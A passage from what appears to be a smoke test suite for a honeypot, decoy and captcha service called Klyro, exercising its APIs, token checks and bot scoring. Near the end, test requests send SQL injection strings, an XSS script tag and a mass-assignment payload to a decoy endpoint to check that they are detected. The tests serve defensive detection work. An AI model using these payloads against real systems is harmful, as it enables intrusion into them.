        assert status == 200 and payload["checkpoints_accepted"] == 1, (status, payload)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {
            "reporter_id": "origin-writer-2",
            "checkpoints": [{"id": "chk-smoke-0001", "offered": 5, "dropped_overflow": 1,
                             "dropped_stale": 2, "failed_flushes": 0}],
        }, token=delivery_key)
        assert status == 200 and payload["checkpoints_accepted"] == 0 and payload["checkpoints_deduplicated"] == 1, (status, payload)

        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {"events": []}, token=delivery_key)
        assert status == 400, (status, payload)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", "not-an-object", token=delivery_key)
        assert status == 400, (status, payload)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {
            "events": [{"id": "evt-bad-0001", "decoy_id": main_id}], "padding": "x" * 40000,
        }, token=delivery_key)
        assert status == 413, (status, payload)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {
            "events": [{"id": "evt-foreign-0001", "decoy_id": block_decoy["id"]}],
        }, token=delivery_key)
        assert status == 403, (status, payload)
        old_day = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() - 40 * 86400))
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {
            "events": [{"id": "evt-stale-0001", "decoy_id": main_id, "occurred_at": old_day}],
        }, token=delivery_key)
        assert status == 400 and "stale" in payload["error"], (status, payload)
        too_many = [{"id": f"evt-bulk-{index:04d}", "decoy_id": main_id} for index in range(101)]
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST", {"events": too_many}, token=delivery_key)
        assert status == 400 and "100" in payload["error"], (status, payload)
        quota_events = [{"id": f"evt-quota-{index:04d}", "decoy_id": main_id} for index in range(60)]
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST",
                                  {"reporter_id": "origin-writer-1", "events": quota_events}, token=delivery_key)
        assert status == 429, (status, payload)

        # Access breakdown by how arrivals reached the decoy.
        status, body, _ = raw_request(base, "/r/dlv-smoke-0001/", headers=decoy_headers)
        assert status == 200, (status, body)
        status, body, _ = raw_request(base, "/r/dlv-unknown-0009/", headers=decoy_headers)
        assert status == 200, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{main_id}", token=tokens[0])
        activity = payload["activity"]
        assert activity["exposure_status"] == "measured_lower_bound", activity
        assert activity["trap_containing_responses"] == 3, activity
        assert activity["recorded_trap_accesses"] == 6, activity
        assert activity["delivery_reporter_ids"] == ["origin-writer-1", "origin-writer-2"], activity
        assert activity["delivery_coverage"] == ["origin_responses_only", "cache_serving_point"], activity
        assert activity["delivery_window_start"].endswith("T00:00:00Z") and activity["delivery_window_end"].endswith("T00:00:00Z"), activity
        assert activity["delivery_last_acknowledged_at"], activity
        assert activity["delivery_property_rejected_attempts_utc_day"] == 1, activity
        assert activity["delivery_producer_rejected_attempts_utc_day"] == 0, activity
        assert activity["delivery_producer_offered_lower_bound"] == 5, activity
        assert activity["delivery_producer_dropped_overflow_lower_bound"] == 1, activity
        assert activity["delivery_producer_dropped_stale_lower_bound"] == 2, activity
        assert activity["delivery_producer_failed_flushes_lower_bound"] == 0, activity
        assert activity["delivery_producer_last_reported_at"], activity
        assert activity["delivered_link_accesses"] == 1 and activity["late_delivered_link_accesses"] == 0, activity
        assert activity["unmatched_delivery_id_accesses"] == 1 and activity["host_probe_accesses"] == 1, activity
        assert activity["unlinked_accesses"] == 3, activity
        assert activity["access_breakdown_window_start"], activity
        assert activity["confirmed_enforcement_outcomes"] is None and activity["access_rate"] is None, activity

        # List filters, sorting, pagination, and short-code search.
        status, listed = request(base, "/api/v1/admin/decoys?page=1&page_size=2&sort=created", token=tokens[0])
        assert status == 200 and len(listed["items"]) == 2 and listed["total"] >= 10 and listed["has_more"] is True, listed
        status, listed2 = request(base, "/api/v1/admin/decoys?page=2&page_size=2&sort=created", token=tokens[0])
        assert status == 200 and [item["id"] for item in listed2["items"]] != [item["id"] for item in listed["items"]], (listed, listed2)
        status, listed = request(base, "/api/v1/admin/decoys?sort=accesses", token=tokens[0])
        assert status == 200 and listed["items"][0]["id"] == main_id, listed["items"][0]
        status, listed = request(base, f"/api/v1/admin/decoys?search={main_code}", token=tokens[0])
        assert status == 200 and listed["total"] == 1 and listed["items"][0]["id"] == main_id, listed
        status, paused_extra = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Paused Trap", "path": "/paused", "is_active": False,
        }, tokens[0])
        assert status == 201 and paused_extra["state"] == "paused", (status, paused_extra)
        status, listed = request(base, "/api/v1/admin/decoys?status=inactive", token=tokens[0])
        assert any(item["id"] == paused_extra["id"] for item in listed["items"]), listed
        assert all(item["state"] != "live" for item in listed["items"]), listed
        status, listed = request(base, "/api/v1/admin/decoys?status=active", token=tokens[0])
        assert all(item["state"] == "live" for item in listed["items"]), listed
        assert not any(item["id"] == paused_extra["id"] for item in listed["items"]), listed
        status, listed = request(base, "/api/v1/admin/decoys?sort=status", token=tokens[0])
        states = [item["state"] for item in listed["items"]]
        assert states[0] == "live" and "paused" in states, states
        for bad_query in ("sort=bad", "status=bad", "page=0", "page_size=101", "page=x"):
            status, payload = request(base, "/api/v1/admin/decoys?" + bad_query, token=tokens[0])
            assert status == 400, (bad_query, status, payload)

        # A revoked delivery key stops working.
        status, revoked_key = request(base, "/api/v1/admin/api-keys", "POST",
                                      {"name": "Temp writer", "scopes": ["decoy-delivery:write"],
                                       "property_id": property_id}, tokens[0])
        assert status == 201, (status, revoked_key)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST",
                                  {"events": [{"id": "evt-temp-0001", "decoy_id": main_id}]},
                                  token=revoked_key["api_key"])
        assert status == 200, (status, payload)
        status, payload = request(base, f"/api/v1/admin/api-keys/{revoked_key['id']}", "DELETE", token=tokens[0])
        assert status == 200 and payload["revoked"] is True, (status, payload)
        status, payload = request(base, "/api/v1/decoy-deliveries", "POST",
                                  {"events": [{"id": "evt-temp-0002", "decoy_id": main_id}]},
                                  token=revoked_key["api_key"])
        assert status == 401, (status, payload)

        # ---------- Admin web dashboard pages ----------
        status, body, headers = raw_request(base, "/admin")
        assert status == 200 and "Klyro | Admin console" in body and "/admin/assets/admin.js" in body, (status, body[:200])
        assert "/admin/assets/admin.css" in body and 'id="login-form"' in body, body[:400]
        assert "text/html" in headers.get("content-type", ""), headers
        for deep_path in ("/admin/", "/admin/decoys", "/admin/detections",
                          "/admin/verified-agents/detections", "/admin/edge",
                          "/admin/bot", "/admin/settings/custom-domains",
                          "/admin/settings/api-keys", "/admin/settings/properties"):
            status, body, _ = raw_request(base, deep_path)
            assert status == 200 and "Klyro | Admin console" in body, (deep_path, status, body[:80])
        status, js_body, headers = raw_request(base, "/admin/assets/admin.js")
        assert status == 200 and "text/javascript" in headers.get("content-type", ""), (status, headers)
        assert "function esc(" in js_body and "Authorization" in js_body and "renderDecoys" in js_body, "admin script is missing safety or section code"
        status, css_body, headers = raw_request(base, "/admin/assets/admin.css")
        assert status == 200 and "text/css" in headers.get("content-type", "") and "--lime: #d3f36b" in css_body, (status, headers)
        status, payload = request(base, "/administrator")
        assert status == 404, (status, payload)

        # ---------- Browser auth pages and Klyro Captcha ----------
        status, login_page, headers = raw_request(base, "/login")
        assert status == 200 and "text/html" in headers.get("content-type", ""), (status, headers)
        assert "Klyro | Sign in or create an account" in login_page and 'id="login-form"' in login_page, login_page[:300]
        assert "/auth.js" in login_page and "/klyro-captcha.js" in login_page and 'href="/signup"' in login_page, login_page[:500]
        status, signup_page, _ = raw_request(base, "/signup")
        assert status == 200 and 'id="signup-form"' in signup_page and 'id="session-view"' in signup_page, signup_page[:300]
        status, auth_js, headers = raw_request(base, "/auth.js")
        assert status == 200 and "text/javascript" in headers.get("content-type", ""), (status, headers)
        assert "/api/v1/auth/web/login" in auth_js and "/api/v1/auth/web/signup" in auth_js, "auth script is missing web auth calls"
        assert "klyro_session" in auth_js and "KlyroCaptcha" in auth_js, "auth script is missing session or captcha wiring"
        assert "fcaptcha" not in auth_js.lower() and "webdecoy" not in auth_js.lower(), "auth script still has old branding"
        status, widget_js, headers = raw_request(base, "/klyro-captcha.js")
        assert status == 200 and "text/javascript" in headers.get("content-type", ""), (status, headers)
        assert "KlyroCaptcha" in widget_js and "klyro_captcha_token" in widget_js, "widget script is missing its public API"
        assert "/api/v1/captcha/challenge" in widget_js and "/api/v1/captcha/verify" in widget_js, "widget script is missing endpoints"
        assert "fcaptcha" not in widget_js.lower() and "webdecoy" not in widget_js.lower(), "widget script still has old branding"
        for deep_path in ("/admin/captcha", "/admin/captcha/"):
            status, body, _ = raw_request(base, deep_path)
            assert status == 200 and "Klyro | Admin console" in body, (deep_path, status, body[:80])
        status, admin_page, _ = raw_request(base, "/admin")
        assert 'id="login-captcha"' in admin_page and '/admin/captcha' in admin_page, "admin login is missing the captcha slot or navigation"
        status, index_page, _ = raw_request(base, "/")
        assert 'href="/login"' in index_page and 'href="/signup"' in index_page and 'id="nav-account"' in index_page, "landing page is missing account links"

        status, api_index = request(base, "/api/v1")
        assert api_index["webAuth"]["login"] == "/api/v1/auth/web/login", api_index["webAuth"]
        assert api_index["webAuth"]["signup"] == "/api/v1/auth/web/signup", api_index["webAuth"]
        assert api_index["captcha"]["verify"] == "/api/v1/captcha/verify", api_index["captcha"]
        assert api_index["captcha"]["siteverify"] == "/api/v1/captcha/siteverify", api_index["captcha"]
        assert api_index["captchaAdmin"]["settings"] == "/api/v1/admin/captcha", api_index["captchaAdmin"]

        status, config = request(base, "/api/v1/captcha/config")
        assert status == 200 and config["enabled"] is True and config["mode"] == "checkbox", config
        assert config["loginEnabled"] is True and config["signupEnabled"] is True, config
        assert config["siteKey"] == "klyro-web" and config["scriptUrl"] == "/klyro-captcha.js", config
        assert config["responseField"] == "klyro_captcha_token" and config["header"] == "X-Klyro-Captcha-Token", config

        status, denied_settings = request(base, "/api/v1/admin/captcha", token=tokens[1])
        assert status == 403, (status, denied_settings)
        status, captcha_settings = request(base, "/api/v1/admin/captcha", token=tokens[0])
        assert status == 200 and captcha_settings["enabled"] is True, (status, captcha_settings)
        assert captcha_settings["difficulty"] == 4 and captcha_settings["threshold"] == 0.5, captcha_settings
        assert captcha_settings["minAgeMs"] == 1200 and captcha_settings["protectSignup"] is True, captcha_settings
        setup = captcha_settings["setup"]
        verify_secret = setup["verifySecret"]
        assert len(verify_secret) == 48 and setup["responseField"] == "klyro_captcha_token", setup
        assert setup["scriptUrl"] == "/klyro-captcha.js" and setup["verifyUrl"] == "/api/v1/captcha/verify", setup
        assert setup["tokenVerifyUrl"] == "/api/v1/captcha/token/verify", setup
        assert any(route["path"] == "/api/v1/auth/web/signup" for route in setup["protectedRoutes"]), setup
        for bad_settings in (
            {"mode": "always"}, {"difficulty": 1}, {"difficulty": 9},
            {"minAgeMs": -1}, {"threshold": 0.01}, {"threshold": 1.5},
            {"siteKey": "bad key!"}, {"enabled": "yes"}, {"unknown": 1},
        ):
            status, payload = request(base, "/api/v1/admin/captcha", "PUT", bad_settings, tokens[0])
            assert status == 400, (bad_settings, status, payload)
        status, updated_settings = request(base, "/api/v1/admin/captcha", "PUT", {"threshold": 0.55, "mode": "invisible"}, tokens[0])
        assert status == 200 and updated_settings["threshold"] == 0.55 and updated_settings["mode"] == "invisible", (status, updated_settings)
        status, restored_settings = request(base, "/api/v1/admin/captcha", "PUT", {"threshold": 0.5, "mode": "checkbox"}, tokens[0])
        assert status == 200 and restored_settings["threshold"] == 0.5 and restored_settings["mode"] == "checkbox", (status, restored_settings)

        status, challenge_text, _ = raw_request(
            base, "/api/v1/captcha/challenge?siteKey=klyro-web",
            headers={"User-Agent": captcha_browser_ua},
        )
        assert status == 200, (status, challenge_text)
        challenge_probe = json.loads(challenge_text)
        assert len(challenge_probe["challengeId"]) == 32 and len(challenge_probe["nonce"]) == 32, challenge_probe
        assert challenge_probe["prefix"].startswith(challenge_probe["challengeId"] + ":"), challenge_probe
        assert challenge_probe["difficulty"] == 4 and challenge_probe["minAgeMs"] == 1200, challenge_probe
        assert challenge_probe["expiresAt"] > int(time.time() * 1000) and len(challenge_probe["sig"]) == 64, challenge_probe
        status, payload = request(base, "/api/v1/captcha/challenge?siteKey=wrong-key")
        assert status == 400 and payload["error"] == "invalid_site_key", (status, payload)

        # A human browser solves the proof of work and receives a signed token.
        status, verified, _, human_json, human_hash = captcha_solve(base, "login")
        assert status == 200 and verified["success"] is True, (status, verified)
        assert verified["token"].startswith("klyro_ct.") and verified["action"] == "login", verified
        assert verified["hostname"] == "127.0.0.1" and verified["mode"] == "checkbox", verified
        assert verified["score"] == 0.0 and verified["reasons"] == [] and verified["recommendation"] == "allow", verified
        assert verified["expiresAt"] > int(time.time() * 1000), verified

        # A wrong or swapped proof of work never mints a token.
        tamper_challenge = json.loads(challenge_text)
        tamper_signals = captcha_signals(tamper_challenge, "login")
        tamper_json = json.dumps(tamper_signals, separators=(",", ":"))
        tamper_hash = hashlib.sha256(tamper_json.encode()).hexdigest()
        tampered_status, tampered_text, _ = raw_request(
            base, "/api/v1/captcha/verify", "POST",
            body={
                "siteKey": "klyro-web", "action": "login", "signals": tamper_signals,
                "signalsJson": tamper_json,
                "powSolution": {"challengeId": tamper_challenge["challengeId"], "nonce": 1,
                                "hash": "0" * 64, "signalsHash": tamper_hash},
            },
            headers={"User-Agent": captcha_browser_ua},
        )
        tampered = json.loads(tampered_text)
        assert tampered_status == 200 and tampered["success"] is False, (tampered_status, tampered)
        assert tampered["reason"] == "pow_not_satisfied" and "token" not in tampered, tampered
        assert tampered["score"] >= 0.9, tampered
        mismatch_status, mismatch_text, _ = raw_request(
            base, "/api/v1/captcha/verify", "POST",
            body={
                "siteKey": "klyro-web", "action": "login", "signals": tamper_signals,
                "signalsJson": tamper_json,
                "powSolution": {"challengeId": tamper_challenge["challengeId"], "nonce": 0,
                                "hash": "0" * 64, "signalsHash": "0" * 64},
            },
            headers={"User-Agent": captcha_browser_ua},
        )
        mismatched = json.loads(mismatch_text)
        assert mismatch_status == 200 and mismatched["success"] is False, (mismatch_status, mismatched)
        assert mismatched["reason"] == "signals_mismatch" and "token" not in mismatched, mismatched

        # An automated browser is blocked by score.
        status, bot_result, _, _, _ = captcha_solve(base, "login", bot=True)
        assert status == 200 and bot_result["success"] is False, (status, bot_result)
        assert bot_result["reason"] == "score_too_high" and "token" not in bot_result, bot_result
        assert bot_result["score"] >= 0.5 and bot_result["recommendation"] != "allow", bot_result
        flagged = {entry["id"] for entry in bot_result["reasons"]}
        assert {"webdriver", "automation_globals", "automated_user_agent"} <= flagged, bot_result["reasons"]

        # Invisible mode scores without a widget click.
        status, invisible_result, _, _, _ = captcha_solve(base, "login", mode="invisible")
        assert status == 200 and invisible_result["success"] is True, (status, invisible_result)
        assert invisible_result["mode"] == "invisible" and invisible_result["token"], invisible_result
        assert invisible_result["score"] < 0.5, invisible_result

        # Token verification is secret-protected and single-use.
        status, token_result = request(base, "/api/v1/captcha/token/verify", "POST",
                                       {"token": verified["token"], "secret": verify_secret})
        assert status == 200 and token_result["valid"] is True, (status, token_result)
        assert token_result["site_key"] == "klyro-web" and token_result["action"] == "login", token_result
        assert token_result["hostname"] == "127.0.0.1" and token_result["score"] == 0.0, token_result
        status, token_result = request(base, "/api/v1/captcha/token/verify", "POST",
                                       {"token": verified["token"], "secret": verify_secret})
        assert status == 200 and token_result["valid"] is False and token_result["reason"] == "token_already_used", token_result
        status, token_result = request(base, "/api/v1/captcha/token/verify", "POST",
                                       {"token": verified["token"], "secret": "wrong-secret"})
        assert status == 401 and token_result["valid"] is False and token_result["reason"] == "invalid_secret", (status, token_result)
        status, forged_result = request(base, "/api/v1/captcha/token/verify", "POST",
                                        {"token": verified["token"][:-4] + "0000", "secret": verify_secret})
        assert status == 200 and forged_result["valid"] is False and forged_result["reason"] == "invalid_signature", forged_result
        ip_token = captcha_token(base, "login")
        status, ip_result = request(base, "/api/v1/captcha/token/verify", "POST",
                                    {"token": ip_token, "secret": verify_secret, "remoteip": "203.0.113.7"})
        assert status == 200 and ip_result["valid"] is False and ip_result["reason"] == "ip_mismatch", ip_result

        # Siteverify accepts JSON and form bodies, and retries are idempotent.
        site_token = captcha_token(base, "login")
        status, site_result = request(base, "/api/v1/captcha/siteverify", "POST",
                                      {"secret": verify_secret, "response": site_token})
        assert status == 200 and site_result["success"] is True and site_result["error-codes"] == [], site_result
        assert site_result["action"] == "login" and site_result["hostname"] == "127.0.0.1", site_result
        assert site_result["score"] < 0.5 and site_result["challenge_ts"].endswith(".000Z"), site_result
        status, site_replay = request(base, "/api/v1/captcha/siteverify", "POST",
                                      {"secret": verify_secret, "response": site_token})
        assert status == 200 and site_replay["success"] is False, site_replay
        assert site_replay["error-codes"] == ["timeout-or-duplicate"], site_replay
        status, site_missing = request(base, "/api/v1/captcha/siteverify", "POST", {"secret": verify_secret})
        assert status == 200 and site_missing["error-codes"] == ["missing-input-response"], site_missing
        status, site_bad_secret = request(base, "/api/v1/captcha/siteverify", "POST",
                                          {"secret": "wrong-secret", "response": "x"})
        assert status == 200 and site_bad_secret["error-codes"] == ["invalid-input-secret"], site_bad_secret
        form_token = captcha_token(base, "login")
        form_body = ("secret=" + verify_secret + "&response=" + urllib.parse.quote(form_token) +
                     "&idempotency_key=smoke-order-1")
        status, form_text, _ = raw_bytes_request(
            base, "/api/v1/captcha/siteverify", "POST", form_body,
            {"Content-Type": "application/x-www-form-urlencoded"},
        )
        form_result = json.loads(form_text)
        assert status == 200 and form_result["success"] is True, (status, form_result)
        status, repeat_text, _ = raw_bytes_request(
            base, "/api/v1/captcha/siteverify", "POST", form_body,
            {"Content-Type": "application/x-www-form-urlencoded"},
        )
        repeat_result = json.loads(repeat_text)
        assert status == 200 and repeat_result["success"] is True, (status, repeat_result)
        assert repeat_result["hostname"] == form_result["hostname"], repeat_result

        # Browser sign up and sign in require a token for their action.
        status, missing_captcha = request(base, "/api/v1/auth/web/signup", "POST",
                                          {"username": "web_player", "password": "test-password-123"})
        assert status == 403 and missing_captcha["error"] == "captcha_required", (status, missing_captcha)
        status, bad_captcha = request(base, "/api/v1/auth/web/signup", "POST",
                                      {"username": "web_player", "password": "test-password-123",
                                       "captchaToken": "klyro_ct.invalid.token"})
        assert status == 403 and bad_captcha["error"] == "captcha_failed", (status, bad_captcha)
        signup_token = captcha_token(base, "signup")
        status, web_user = request(base, "/api/v1/auth/web/signup", "POST",
                                   {"username": "web_player", "password": "test-password-123",
                                    "displayName": "Web Player", "captchaToken": signup_token})
        assert status == 201 and web_user["username"] == "web_player", (status, web_user)
        assert web_user["role"] == "user" and web_user["displayName"] == "Web Player", web_user
        assert web_user["token"], web_user
        status, web_me = request(base, "/api/v1/users/me", token=web_user["token"])
        assert status == 200 and web_me["username"] == "web_player", (status, web_me)

        status, missing_login_captcha = request(base, "/api/v1/auth/web/login", "POST",
                                                {"username": "web_player", "password": "test-password-123"})
        assert status == 403 and missing_login_captcha["error"] == "captcha_required", (status, missing_login_captcha)
        wrong_action_token = captcha_token(base, "signup")
        status, wrong_action = request(base, "/api/v1/auth/web/login", "POST",
                                       {"username": "web_player", "password": "test-password-123",
                                        "captchaToken": wrong_action_token})
        assert status == 403 and wrong_action["error"] == "captcha_failed", (status, wrong_action)
        assert wrong_action["reason"] == "action_mismatch", wrong_action
        login_token = captcha_token(base, "login")
        status, web_login = request(base, "/api/v1/auth/web/login", "POST",
                                    {"username": "web_player", "password": "test-password-123",
                                     "captchaToken": login_token})
        assert status == 200 and web_login["token"] and web_login["username"] == "web_player", (status, web_login)
        replay_token = captcha_token(base, "login")
        status, first_login = request(base, "/api/v1/auth/web/login", "POST",
                                      {"username": "web_player", "password": "test-password-123",
                                       "captchaToken": replay_token})
        assert status == 200 and first_login["token"], (status, first_login)
        status, replayed_login = request(base, "/api/v1/auth/web/login", "POST",
                                         {"username": "web_player", "password": "test-password-123",
                                          "captchaToken": replay_token})
        assert status == 403 and replayed_login["error"] == "captcha_failed", (status, replayed_login)
        assert replayed_login["reason"] == "token_already_used", replayed_login
        # The header form of the token is accepted too.
        header_token = captcha_token(base, "login")
        header_status, header_text, _ = raw_request(
            base, "/api/v1/auth/web/login", "POST",
            body={"username": "web_player", "password": "test-password-123"},
            headers={"X-Klyro-Captcha-Token": header_token},
        )
        header_login = json.loads(header_text)
        assert header_status == 200 and header_login["token"], (header_status, header_login)
        admin_login_token = captcha_token(base, "login")
        status, admin_web_login = request(base, "/api/v1/auth/web/login", "POST",
                                          {"username": "first_player", "password": "test-password-123",
                                           "captchaToken": admin_login_token})
        assert status == 200 and admin_web_login["role"] == "admin" and admin_web_login["token"], (status, admin_web_login)

        status, verdicts = request(base, "/api/v1/admin/captcha/verdicts?limit=10", token=tokens[0])
        assert status == 200 and len(verdicts["items"]) >= 5, (status, verdicts)
        latest = verdicts["items"][0]
        assert {"id", "action", "mode", "score", "passed", "reason", "reasons", "ipHash", "createdAt"} <= set(latest), latest
        assert len(latest["ipHash"]) <= 19, latest
        status, captcha_settings = request(base, "/api/v1/admin/captcha", token=tokens[0])
        stats = captcha_settings["stats"]
        assert stats["total"] >= 6 and stats["passed"] >= 3, stats
        assert stats["failed"] >= 2 and stats["redeemed"] >= 1, stats
        assert captcha_settings["actions"] and any(item["action"] in ("login", "signup") for item in captcha_settings["actions"]), captcha_settings["actions"]
        status, rotated = request(base, "/api/v1/admin/captcha/rotate-secret", "POST", {}, tokens[0])
        assert status == 200 and len(rotated["verifySecret"]) == 48, (status, rotated)
        assert rotated["verifySecret"] != verify_secret, rotated
        status, old_secret = request(base, "/api/v1/captcha/token/verify", "POST",
                                     {"token": "x", "secret": verify_secret})
        assert status == 401, (status, old_secret)
        status, new_secret = request(base, "/api/v1/captcha/siteverify", "POST",
                                     {"secret": rotated["verifySecret"], "response": "x"})
        assert status == 200 and new_secret["error-codes"] == ["invalid-input-response"], (status, new_secret)

        # ---------- API keys: scopes, defaults, validation, validate-key ----------
        status, default_key = request(base, "/api/v1/admin/api-keys", "POST",
                                      {"name": "Default scopes"}, tokens[0])
        assert status == 201, (status, default_key)
        default_scopes_key = default_key["api_key"]
        assert default_key["scopes"] == ["detections:read", "detections:write"], default_key
        assert default_key["property_id"] is None and default_key["last_used_at"] is None, default_key
        assert len(default_key["api_key"]) == len("sk_live_") + 32, default_key["api_key"]
        assert default_key["key_prefix"] == default_key["api_key"][:16], default_key
        for bad_key in (
            {"name": "Unknown scope", "scopes": ["admin:all"]},
            {"name": "No scopes", "scopes": []},
            {"name": "Automation without property", "scopes": ["automation:read"]},
            {"name": "Delivery without property", "scopes": ["decoy-delivery:write"]},
            {"name": "Bad property", "scopes": ["detections:read"], "property_id": 999999},
            {"name": "", "scopes": ["detections:read"]},
        ):
            status, payload = request(base, "/api/v1/admin/api-keys", "POST", bad_key, tokens[0])
            assert status == 400, (bad_key, status, payload)
        status, validated = request(base, "/api/v1/auth/validate-key", token=default_scopes_key)
        assert status == 200 and validated["valid"] is True and validated["key_id"] == default_key["id"], (status, validated)
        assert validated["scopes"] == ["detections:read", "detections:write"], validated
        assert validated["property_id"] is None and validated["property"] is None, validated
        assert validated["last_used_at"] and validated["created_at"], validated
        status, payload = request(base, "/api/v1/auth/validate-key", token="sk_live_invalid-key")
        assert status == 401, (status, payload)
        status, payload = request(base, "/api/v1/admin/decoys", token=default_scopes_key)
        assert status == 401, (status, payload)
        status, key_rows = request(base, "/api/v1/admin/api-keys", token=tokens[0])
        default_row = next(item for item in key_rows["items"] if item["id"] == default_key["id"])
        assert default_row["last_used_at"] and "api_key" not in default_row, default_row

        # Domains via API key (domains:read / domains:write).
        status, domain_reader_created = request(base, "/api/v1/admin/api-keys", "POST",
                                                {"name": "Domain reader", "scopes": ["domains:read"]}, tokens[0])
        assert status == 201 and domain_reader_created["scopes"] == ["domains:read"], (status, domain_reader_created)
        domain_reader = domain_reader_created["api_key"]
        status, domain_writer_created = request(base, "/api/v1/admin/api-keys", "POST",
                                                {"name": "Domain writer", "scopes": ["domains:read", "domains:write"]}, tokens[0])
        assert status == 201, (status, domain_writer_created)
        domain_writer = domain_writer_created["api_key"]
        status, payload = request(base, "/api/v1/domains", token=default_scopes_key)
        assert status == 403 and "domains:read" in payload["error"], (status, payload)
        status, domains_list = request(base, "/api/v1/domains", token=domain_reader)
        assert status == 200 and any(item["domain"] == "pending.klyro.test" for item in domains_list["items"]), domains_list
        status, payload = request(base, "/api/v1/domains", "POST",
                                  {"domain": "nope.klyro.test"}, token=domain_reader)
        assert status == 403, (status, payload)
        status, api_domain = request(base, "/api/v1/domains", "POST",
                                     {"domain": "apikey.klyro.test", "record_type": "CNAME"}, token=domain_writer)
        assert status == 201 and api_domain["verified"] is False, (status, api_domain)
        status, payload = request(base, f"/api/v1/domains/{api_domain['id']}/verify", "POST",
                                  {"dns_record": "wrong"}, token=domain_writer)
        assert status == 400, (status, payload)
        status, payload = request(base, f"/api/v1/domains/{api_domain['id']}/verify", "POST",
                                  {"dns_record": api_domain["verification_token"]}, token=domain_writer)
        assert status == 200 and payload["verified"] is True, (status, payload)

        # Second property keeps endpoint receipts apart from the first property quota.
        status, second_property = request(base, "/api/v1/admin/properties", "POST", {"name": "API property"}, tokens[0])
        assert status == 201, (status, second_property)
        api_property_id = second_property["id"]

        # ---------- Endpoint decoys ----------
        status, endpoint = request(base, "/api/v1/admin/decoys", "POST", {
            "name": "Admin API Honeypot",
            "path": "/api/v1/admin/users",
            "trigger_action": "log",
            "decoy_type": "endpoint",
            "allowed_methods": ["POST", "PUT"],
            "capture_body": True,
            "expected_content_type": "application/json",
            "property_id": api_property_id,
        }, tokens[0])
        assert status == 201, (status, endpoint)
        endpoint_id = endpoint["id"]
        assert endpoint["decoy_type"] == "endpoint", endpoint
        assert endpoint["allowed_methods"] == ["POST", "PUT"], endpoint
        assert endpoint["capture_body"] is True and endpoint["expected_content_type"] == "application/json", endpoint
        assert endpoint["url"] == f"https://{endpoint['short_code']}.d.klyro.test/api/v1/admin/users", endpoint
        endpoint_host = f"{endpoint['short_code']}.d.klyro.test"
        ep_base_headers = {"Host": endpoint_host, "User-Agent": "smoke-endpoint-scanner/1.0"}

        # Disallowed methods answer 405 and record no detection.
        status, body, _ = raw_request(base, "/api/v1/admin/users", "GET", headers=ep_base_headers)
        assert status == 405 and json.loads(body) == {"error": "method not allowed"}, (status, body)
        # Shared endpoint decoys answer only their exact path.
        status, body, _ = raw_request(base, "/api/other/path", headers=ep_base_headers)
        assert status == 404, (status, body)
        status, payload = request(base, f"/api/v1/admin/decoys/{endpoint_id}", token=tokens[0])
        assert payload["clicks_count"] == 0 and payload["activity"]["recorded_trap_accesses"] == 0, payload

        # Detection 1: SQL injection with auth header.
        status, body, _ = raw_request(base, "/api/v1/admin/users", "POST",
                                      {"username": "admin", "password": "' OR '1'='1"},
                                      headers={**ep_base_headers, "Authorization": "Bearer fake-session-token"})
        assert status == 200 and json.loads(body) == {"status": "ok"}, (status, body)
        status, eps = request(base, f"/api/v1/admin/decoys/{endpoint_id}/detections", token=tokens[0])
        assert status == 200 and eps["total"] == 1, eps
        sqli = eps["items"][0]
        assert sqli["source"] == "endpoint" and sqli["kind"] == "access" and sqli["method"] == "POST", sqli
        assert sqli["request_method"] == "POST" and sqli["content_type"] == "application/json", sqli
        assert sqli["request_body_size"] > 0 and sqli["has_auth_header"] is True, sqli
        assert sqli["attack_signatures"] == ["sql_injection"], sqli
        assert sqli["attack_signature_score"] == 50 and sqli["unified_score"] == 70, sqli
        assert sqli["threat_category"] == "attacker", sqli
        assert sqli["mitre"]["tactic"]["id"] == "TA0043" and sqli["mitre"]["tactic"]["name"] == "Reconnaissance", sqli["mitre"]
        assert sqli["mitre"]["techniques"], sqli["mitre"]
        assert sqli["metadata"]["path"] == "/api/v1/admin/users" and sqli["metadata"]["request_method"] == "POST", sqli["metadata"]
        assert "' OR '1'='1" in sqli["metadata"]["request_body"], sqli["metadata"]
        assert sqli["metadata"]["attack_signatures"] == ["sql_injection"], sqli["metadata"]
        assert sqli["property_id"] == api_property_id and sqli["arrival"] == "unlinked", sqli

        # Detection 2: benign JSON still scores 20 as scanner.
        status, body, _ = raw_request(base, "/api/v1/admin/users", "POST", {"name": "test"}, headers=ep_base_headers)
        assert status == 200, (status, body)
        # Detection 3: XSS.
        status, body, _ = raw_request(base, "/api/v1/admin/users", "PUT",
                                      {"comment": "<script>alert(1)</script>"}, headers=ep_base_headers)
        assert status == 200, (status, body)
        # Detection 4: SQL injection plus mass assignment.
        status, body, _ = raw_request(base, "/api/v1/admin/users", "POST",
                                      {"role": "admin", "q": "1 UNION SELECT * FROM users"}, headers=ep_base_headers)
        assert status == 200, (status, body)
        # Detection 5: a large body is stored truncated to 10 KB.
        large_body = json.dumps({"pad": "A" * 11000, "q": "' OR '1'='1"})
        status, body, _ = raw_bytes_request(base, "/api/v1/admin/users", "POST", large_body,
                                            headers={**ep_base_headers, "Content-Type": "application/json"})
        assert status == 200, (status, body[:120])
        status, eps = request(base, f"/api/v1/admin/decoys/{endpoint_id}/detections", token=tokens[0])
        assert eps["total"] == 5, eps["total"]
        benign = next(item for item in eps["items"] if item["unified_score"] == 20)
        assert benign["has_auth_header"] is False and benign["attack_signatures"] == [], benign
        assert benign["attack_signature_score"] == 0 and benign["threat_category"] == "scanner", benign
        assert benign["metadata"]["request_body"] == '{"name": "test"}', benign["metadata"]
        xss = next(item for item in eps["items"] if item["attack_signatures"] == ["xss"])
        assert xss["attack_signature_score"] == 40 and xss["unified_score"] == 60 and xss["threat_category"] == "attacker", xss
        multi = next(item for item in eps["items"] if len(item["attack_signatures"]) == 2)
        assert multi["attack_signatures"] == ["sql_injection", "mass_assignment"], multi
        assert multi["attack_signature_score"] == 70 and multi["unified_score"] == 90, multi
